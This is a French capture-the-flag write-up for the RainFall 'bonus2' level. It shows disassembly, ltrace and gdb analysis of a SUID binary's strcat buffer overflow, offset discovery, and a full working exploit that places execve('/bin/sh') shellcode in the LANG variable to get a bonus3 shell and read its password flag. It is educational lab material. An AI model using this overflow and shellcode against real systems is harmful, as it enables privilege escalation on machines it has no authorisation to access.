# BONUS2

`bonus2` est un programme SUID appartenant à `bonus3`.

``` bash
bonus2@RainFall:~$ ls -la
total 17
dr-xr-x---+ 1 bonus2 bonus2   80 Mar  6  2016 .
dr-x--x--x  1 root   root    340 Sep 23  2015 ..
-rw-r--r--  1 bonus2 bonus2  220 Apr  3  2012 .bash_logout
-rw-r--r--  1 bonus2 bonus2 3530 Sep 23  2015 .bashrc
-rw-r--r--+ 1 bonus2 bonus2   65 Sep 23  2015 .pass
-rw-r--r--  1 bonus2 bonus2  675 Apr  3  2012 .profile
-rwsr-s---+ 1 bonus3 users  5664 Mar  6  2016 bonus2
```

## Analyse

Le programme attend exactement deux arguments :

``` bash
   0x08048538 <+15>:	cmp    DWORD PTR [ebp+0x8],0x3
   0x0804853c <+19>:	je     0x8048548 <main+31>
```

`argv[1]` est copié avec `strncpy()` sur 40 octets dans un buffer local, puis `argv[2]' est copié juste à la suite sur 32 octets, formant un buffer combiné de 76 octets.

Le programme regarde ensuite la variable d'environnement `LANG`.

``` bash
bonus2@RainFall:~$ ltrace ./bonus2 aaaaaaaaaaaa bbbbbbbbbb
__libc_start_main(0x8048529, 3, 0xbffff7d4, 0x8048640, 0x80486b0 <unfinished ...>
strncpy(0xbffff6d0, "aaaaaaaaaaaa", 40)                                   = 0xbffff6d0
strncpy(0xbffff6f8, "bbbbbbbbbb", 32)                                     = 0xbffff6f8
getenv("LANG")                                                            = "en_US.UTF-8"
memcmp(0xbfffff16, 0x804873d, 2, 0xb7fff918, 0)                           = -1
memcmp(0xbfffff16, 0x8048740, 2, 0xb7fff918, 0)                           = -1
strcat("Hello ", "aaaaaaaaaaaa")                                          = "Hello aaaaaaaaaaaa"
puts("Hello aaaaaaaaaaaa"Hello aaaaaaaaaaaa
)                                                = 19
+++ exited (status 19) +++
```

`memcmp` compare les deux premiers octets de la variable d'environnement pour mettre à jour la globale `language` à 0, si elle correspond à "en", 1 à "fi" ou 2 si elle correspond à "nl".

``` c
if (memcmp(lang_env, "fi", 2) == 0)
   language = 1;
else if (memcmp(lang_env, "nl", 2) == 0)
   language = 2;
```

Le buffer combiné (76 octets) est ensuite copié sur la pile et `greetuser()` est appelé.

``` bash
bonus2@RainFall:~$ ./bonus2 aaaa bbbb
Hello aaaa
```

Dans `greetuser()`, selon la valeur de `language`, un préfixe de salutation est copié dans un buffer local de 72 octets (`ebp-0x48`).

Puis:
``` bash
   0x0804850a <+134>:	lea    eax,[ebp+0x8]
   0x0804850d <+137>:	mov    DWORD PTR [esp+0x4],eax
   0x08048511 <+141>:	lea    eax,[ebp-0x48]
   0x08048514 <+144>:	mov    DWORD PTR [esp],eax
   0x08048517 <+147>:	call   0x8048370 <strcat@plt>   
   0x0804851c <+152>:	lea    eax,[ebp-0x48]
   0x0804851f <+155>:	mov    DWORD PTR [esp],eax
   0x08048522 <+158>:	call   0x8048390 <puts@plt>  
```

Le `strcat()` colle `argv[1]` + `argv[2]` (76 octets) à la suite du préfixe, dans un buffer de 72 octets, sans aucune vérification de taille. 

`strncpy()` ne rajoute un octet nul en fin de destination que si la chaîne source est plus courte que n. Si `argv[1]` fait 40 octets ou plus, les 40 octets copiés ne sont suivis d'aucun nul. Pareil pour `argv[2]` avec ses 32 octets. Résultat : la longueur de la chaîne que `strcat()` va recopier dépend fortement du contenu exact fourni, et pas d'une taille fixe de 76 octets comme on pourrait le croire au premier abord.

Cela permet d'écraser le `saved ebp` et l'adresse de retour de `greetuser()`


## Recherche de l'offset

Il faut d'abord fixer la langue de la variable d'environnement.
Le choix de la langue modifie la longueur du préfixe copié dans le buffer `greetuser()`.

Les chaines utilisées sont :
``` asm
; language = 0
0x8048710 // "Hello "

; language = 1
0x8048717 // "Hyvää päivää " == 18 octets

; language = 2 
0x804872a // "Goedemiddag! "
```

Le préfixe finnois est plus long que celui pour l'anglais et c'est celui-ci qui va nous intéresser pour écraser `eip`.



Le buffer de `greetuser` fait 72 octets, donc logiquement l'adresse de retour devrait commencer a un offset autour de 76 (72 + 4 pour le saved ebp)

`strcat()` écrit à partir de la fin du préfixe (avec un offset de 18) la chaine combinée (argv[1] + argv[2]). Pour écraser l'eip, le totale des chaines préfixe + argv[1] + argv[2]  doivent correspondre au moins à 76 octets.

On remplir complètement argv[1] (40 octets) et placer dans argv[2] un remplissage avec des blocs de lettres différentes dans `argv[2]` pour identifier l'emplacement exact de eip:

``` bash
(gdb) run $(python2 -c 'import sys; sys.stdout.write("A"*40)') $(python2 -c 'import sys; sys.stdout.write("B"*4 + "C"*4 + "D"*4 + "E"*4 + "F"*4 + "G"*4)')

Starting program: /home/user/bonus2/bonus2 $(python2 -c 'import sys; sys.stdout.write("A"*40)') $(python2 -c 'import sys; sys.stdout.write("B"*4 + "C"*4 + "D"*4 + "E"*4 + "F"*4 + "G"*4)')
Hyvää päivää AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBCCCCDDDDEEEEFFFFGGGG

Program received signal SIGSEGV, Segmentation fault.
0x47474646 in ?? ()
```

``` bash
(gdb) run $(python2 -c 'import sys; sys.stdout.write("A"*40)') $(python2 -c 'import sys; sys.stdout.write("B"*18 + "C"*4)')

Starting program: /home/user/bonus2/bonus2 $(python2 -c 'import sys; sys.stdout.write("A"*40)') $(python2 -c 'import sys; sys.stdout.write("B"*18 + "C"*4)')
Hyvää päivää AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBBBBBBBBBBBBCCCC

Program received signal SIGSEGV, Segmentation fault.
0x43434343 in ?? ()
```


On a trouvé l'offset pour l'eip mais L'espace disponible dans `argv[1]/argv[2]` est trop petit pour y loger confortablement un NOP sled et un shellcode de facon fiable. La solution consiste à placer le shellcode ailleurs : dans la variable d'environnement `LANG`.

``` bash
export LANG=$(python2 -c 'import sys; sys.stdout.write("fi" + "\x90" * 100 + "\x6a\x31\x58\x99\xcd\x80\x89\xc3\x89\xc1\x6a\x46\x58\xcd\x80\xb0\x0b\x52\x68\x6e\x2f\x73\x68\x68\x2f\x2f\x62\x69\x89\xe3\x89\xd1\xcd\x80")')
```

La variable d'environnement se retrouve sur la pile, et son adresse peut être retrouvée dans gdb :

``` bash
(gdb) x/20s *((char**)environ)
[...]
0xbffffea6:	 "LANG=fi\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220j1X\231\315\200\211\303\211\301jFX\315\200\260\vRhn/shh//bi\211\343\211\321\315\200"
0xbfffff34:	 "LINES=39"
0xbfffff3d:	 "HOME=/home/user/bonus2"
```

## Exploit

On remplit `argv[1]` et `argv[2]` pour atteindre l'adresse de retour, puis on écrase celle-ci par une adresse pointant dans le NOP sled de `LANG`: 

``` bash
bonus2@RainFall:~$ ./bonus2 $(python2 -c 'import sys; sys.stdout.write("A"*40)') $(python2 -c 'import sys; sys.stdout.write("B"*18 + "\xb5\xfe\xff\xbf" + "D"*4 + "E"*5)')
```
``` bash
Hyvää päivää AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBBBBBBBBBBBB����DDDDEEEEE
$ 
```

Le programme saute dans le NOP sled de LANG, glisse jusqu'au shellcode et exécute `execve("/bin/sh")` avec les droits de `bonus3` :

``` bash
$ id
uid=2013(bonus3) gid=2012(bonus2) egid=100(users) groups=2013(bonus3),100(users),2012(bonus2)
$ cat /home/user/bonus3/.pass
71d449df0f960b36e0055eb58c14d0f5d0ddc0b35328d657f91cf0df15910587
```
